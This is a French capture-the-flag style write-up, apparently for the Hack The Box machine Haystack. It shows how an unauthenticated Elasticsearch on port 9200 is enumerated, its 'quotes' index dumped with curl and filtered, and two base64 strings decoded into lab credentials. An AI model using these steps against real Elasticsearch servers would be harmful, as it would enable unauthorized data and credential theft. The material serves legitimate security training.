---
icon: chart-simple
---

# Elasticsearch - 9200

{% hint style="info" %}
Elasticsearch est un moteur de recherche et d'analyse en temps réel, utilisé pour indexer et rechercher rapidement de grands volumes de données. Il s'intègre dans le stack ELK pour offrir des fonctionnalités avancées de visualisation et d'analyse des données.
{% endhint %}

### ElasticSearch - Fuite d'Informations

#### Le port 9200 héberge ElasticSearch en version 6.4.2.

<figure><img src="../.gitbook/assets/image (2346).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../.gitbook/assets/image (2342).png" alt=""><figcaption></figcaption></figure>

En accédant à l'URL `/_cat/indices?`, nous obtenons une liste d'indices avec leurs UUID. Pour extraire le contenu d'un indice, nous utilisons l'URL suivante :

`http://haystack.htb:9200/<index>/_search?pretty=true&size=1000`

<figure><img src="../.gitbook/assets/image (2350).png" alt=""><figcaption></figcaption></figure>

**Filtrage des Données avec Curl**

En utilisant l'indice `quotes` et en filtrant sur le mot clé _clave_, nous trouvons des informations pertinentes :

```bash
curl -s -X GET "http://haystack.htb:9200/quotes/_search?pretty=true&size=1000" | jq | grep -Ei "clave"
```

<figure><img src="../.gitbook/assets/image (2351).png" alt=""><figcaption></figcaption></figure>

**Décodage des Chaînes Encodées en base64**

Nous obtenons deux chaînes encodées en base64 qui, une fois décodées, révèlent les informations d'identification :

```bash
echo -n "cGFzczogc3BhbmlzaC5pcy5rZXk=" | base64 -d; echo
echo -n "dXNlcjogc2VjdXJpdHkg" | base64 -d; echo
```

<figure><img src="../.gitbook/assets/image (2347).png" alt=""><figcaption></figcaption></figure>

**Utilisateur :** `security`\
**Mot de Passe :** `spanish.is.key`
